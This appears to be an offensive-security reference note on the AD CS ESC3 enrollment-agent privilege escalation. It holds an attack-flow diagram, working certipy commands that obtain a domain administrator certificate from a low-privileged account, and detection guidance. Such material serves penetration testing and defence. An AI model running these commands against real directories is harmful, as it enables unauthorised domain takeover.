---
note_id: AD-4C-08
title: "AD CS ESC3 (enrollment-agent policy)"
type: technique
phase: privesc
mitre: [T1649]
impact_tier: standard
state_modifying: false
tools: [certipy, certify]
canvas_node_id: d27b84a721ae
tags: [active-directory, technique, phase/privesc, mitre/T1649]
---

# AD CS ESC3 (enrollment-agent policy)

**MITRE:** `T1649`  |  **Phase:** `privesc`  |  **Tools:** `certipy`, `certify`
> **Detection:** Monitor enrollment-agent issuance, requester/subject differences, required signatures, and enrollment-agent template ACL changes.

---

### Affected object / attribute
**Certificate template** with the **Certificate Request Agent EKU** and low-priv enrolment.

### Concept (deep)
The attacker obtains an **agent certificate**, then uses it to request a certificate **on behalf of** a privileged user. This is a **two-stage chain**: enrol agent → enrol on-behalf-of.

### Attack flow (Mermaid)
```mermaid
flowchart TD
    A[lowpriv] --> B[Enrol Agent Certificate]
    B --> C[Request on-behalf-of Administrator]
    C --> D[Certificate for Administrator]
    D --> E[PKINIT → DA]
```

### Commands
```bash
# ── Step 1 — obtain agent certificate ───────────────────────────────
certipy req -u lowpriv@corp.local -p 'Password123!' \
  -ca CORP-CA -template AgentTemplate

# ── Step 2 — request on behalf of administrator ──────────────────────
certipy req -u lowpriv@corp.local -p 'Password123!' \
  -ca CORP-CA -template User \
  -on-behalf-of 'CORP\administrator' \
  -pfx agent.pfx

# ── Authenticate ─────────────────────────────────────────────────────
certipy auth -pfx administrator.pfx -dc-ip 10.10.10.5
```

### Detection
**4886** with **`RequesterName` ≠ `Subject`** (on-behalf-of) in the CA log. Restrict agent templates to enrolment agents.

---

## Connections
- **Parent MOC:** [[04c - AD CS Exploitation Pipeline]]
- **Downstream / Next Steps:** [[AD CS ESC9 (missing security extension)]] *(agent / no SID ext)*
- **Related Concepts:** [[ADCS ESC1]], [[AD CS ESC2 (broad certificate purpose)]], [[AD CS ESC taxonomy overview]]
- **Tools Used:** [[Certipy]], [[Certify]]
- **Visual Map:** [[AD.canvas]]
